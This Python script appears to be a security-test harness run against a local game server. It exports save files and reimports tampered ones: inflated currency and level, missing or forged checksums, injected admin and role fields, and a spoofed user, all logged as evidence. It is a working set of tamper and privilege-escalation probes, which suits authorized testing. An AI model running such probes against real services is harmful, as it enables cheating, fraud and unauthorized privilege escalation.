#!/usr/bin/env python3
"""Cloud Ranch save export/import tamper probes."""
import urllib.request, urllib.error, http.cookiejar, json, time, copy

BASE = "http://127.0.0.1:8791"
LOG = open("evidence/11_save_tamper_tests.log", "a")

def log(line=""):
    print(line); LOG.write(line + "\n"); LOG.flush()

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def call(method, path, body=None, label=""):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method,
                                 headers={"Content-Type": "application/json"} if data is not None else {})
    try:
        r = op.open(req); status, text = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode()
    log(f"\n### {label}\n{method} {BASE}{path}")
    if body is not None: log("PAYLOAD: " + json.dumps(body, ensure_ascii=False))
    log(f"STATUS: {status}\nRESPONSE: {text}")
    return status, text

def state(label):
    st, t = call("GET", "/api/state", None, label)
    return json.loads(t)

log("=" * 70)
log(f"SAVE TAMPER PROBE RUN started_at={time.time()}")
call("POST", "/api/login", {"guest": True}, "login guest")
state("baseline state")
st, export_text = call("GET", "/api/save", None, "export save S0")
s0 = json.loads(export_text)

# S1: tampered stats, old original checksum kept
s1 = copy.deepcopy(s0)
s1["coins"] = 777777
s1["gems"] = 888
s1["level"] = 999
s1["inventory"] = ["被篡改的背包", "传奇金锄头"]
call("POST", "/api/save/import", s1, "S1 import tampered coins/gems/level/inventory, ORIGINAL checksum")
state("state after S1")

# S2: tampered, checksum removed
s2 = copy.deepcopy(s1); s2.pop("checksum", None)
call("POST", "/api/save/import", s2, "S2 import tampered, NO checksum field")
state("state after S2")

# S3: tampered, checksum forged garbage
s3 = copy.deepcopy(s1); s3["checksum"] = "deadbeefdeadbeef"
call("POST", "/api/save/import", s3, "S3 import tampered, checksum='deadbeefdeadbeef'")
state("state after S3")

# S4: role escalation / admin / banned fields injected
st, export_text = call("GET", "/api/save", None, "export save S4-base")
s4 = json.loads(export_text)
s4["coins"] = 424242
s4["role"] = "admin"
s4["banned"] = False
s4["is_admin"] = True
s4["admin"] = True
call("POST", "/api/save/import", s4, "S4 import with role=admin/is_admin/admin/banned fields")
state("state after S4")
call("GET", "/api/save", None, "export save after S4")

# S5: user field spoof -> 'admin' / another user
st, export_text = call("GET", "/api/save", None, "export save S5-base")
s5 = json.loads(export_text)
s5["user"] = "admin"
s5["coins"] = 555555
call("POST", "/api/save/import", s5, "S5 import with user='admin'")
state("state after S5")

# S6: import into a DIFFERENT fresh session (cross-account)
cj2 = http.cookiejar.CookieJar()
op2 = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj2))
req = urllib.request.Request(BASE + "/api/login", data=json.dumps({"guest": True}).encode(),
                             headers={"Content-Type": "application/json"}, method="POST")
r = op2.open(req); log("\n### login guest B\nRESPONSE: " + r.read().decode())
# build a fresh save B, then tamper with captured save from A (which has A's user + checksum)
req = urllib.request.Request(BASE + "/api/save", method="GET")
save_b = json.loads(op2.open(req).read().decode())
log("\n### export save B\nRESPONSE: " + json.dumps(save_b, ensure_ascii=False))
s6 = copy.deepcopy(save_b)
s6["coins"] = 666666; s6["gems"] = 666
req = urllib.request.Request(BASE + "/api/save/import", data=json.dumps(s6).encode(),
                             headers={"Content-Type": "application/json"}, method="POST")
try:
    r = op2.open(req); log("\n### S6 session B imports tampered own save, original checksum\nSTATUS: %s\nRESPONSE: %s" % (r.status, r.read().decode()))
except urllib.error.HTTPError as e:
    log("\n### S6 session B imports tampered own save, original checksum\nSTATUS: %s\nRESPONSE: %s" % (e.code, e.read().decode()))
req = urllib.request.Request(BASE + "/api/state", method="GET")
log("\n### state of session B after S6\nRESPONSE: " + op2.open(req).read().decode())
log("\nDONE")
